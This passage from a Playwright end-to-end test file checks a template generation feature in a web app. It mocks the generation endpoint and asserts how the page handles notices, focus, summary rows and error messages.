    await expect(notice).toContainText('Template draft ready');
    await notice.getByTestId('generation-end-notice-show').click();
    await expect(notice).toHaveCount(0);
    const review = page.getByTestId('generate-review-CustomHeader');
    await expect(review).toBeFocused();
    await expect(review).toBeInViewport();
  });

  test('a half pair Apply leaves alone is summarised as not applied, and not counted as a change', async ({ page }) => {
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await route.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({ target: 'bundle', valid: false, issues: [truncationIssue], slots: { CustomHeader: '<h1>Half</h1>', CustomCSS: '.card{}' } }),
      });
    }));
    await page.goto('/category/new');
    await expect(page.getByTestId('template-bundle-generate-button')).toBeVisible({ timeout: 10000 });
    await page.getByTestId('template-bundle-generate-prompt').fill('a card');
    await page.getByTestId('template-bundle-generate-button').click();
    await sendDisclosure(page);
    const review = page.getByTestId('template-bundle-review');
    await expect(review).toHaveAttribute('data-outcome', 'review', { timeout: 10000 });
    const summary = page.getByTestId('template-bundle-summary');
    await expect(summary).toContainText('1 slot changes, 1 not applied');
    await expect(page.getByTestId('template-bundle-summary-row-CustomHeader')).toContainText('Not applied');
    await expect(page.getByTestId('template-bundle-summary-row-CustomCSS')).toContainText('New: 1 line');
  });

  test('a failure out of sight leads to the error message', async ({ page }) => {
    let release!: () => void;
    const released = new Promise<void>((resolve) => { release = resolve; });
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await released;
      await route.fulfill({ status: 502, contentType: 'application/json', body: JSON.stringify({ error: 'The provider is unavailable.' }) });
    }));
    await page.goto('/category/new');
    await expect(page.getByTestId('generate-button-CustomHeader')).toBeVisible({ timeout: 10000 });
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await sendDisclosure(page);
    await page.evaluate(() => window.scrollTo(0, 0));
    await page.locator('input[name="name"]').focus();
    release();

    const notice = page.getByTestId('generation-end-notice');
    await expect(notice).toContainText('Template generation failed', { timeout: 10000 });
    await notice.getByTestId('generation-end-notice-show').click();
    const error = page.getByTestId('generate-error-CustomHeader');
    await expect(error).toBeFocused();
    await expect(error).toBeInViewport();
  });

  test('a run that ends on screen shows no notice', async ({ page }) => {
    await page.route('**/v1/category/generateTemplate', withDisclosure(async (route) => {
      await route.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({ target: 'bundle', valid: true, explanation: 'x', slots: { CustomHeader: '<h1>Draft</h1>', CustomHeaderCSS: '' } }),
      });
    }));
    await page.goto('/category/new');
    await expect(page.getByTestId('generate-button-CustomHeader')).toBeVisible({ timeout: 10000 });
    await page.getByTestId('generate-prompt-CustomHeader').fill('a header');
    await page.getByTestId('generate-button-CustomHeader').click();
    await sendDisclosure(page);
    await expect(page.getByTestId('generate-review-CustomHeader')).toBeVisible({ timeout: 10000 });
    await page.waitForTimeout(200);
    await expect(page.getByTestId('generation-end-notice')).toHaveCount(0);
  });
});
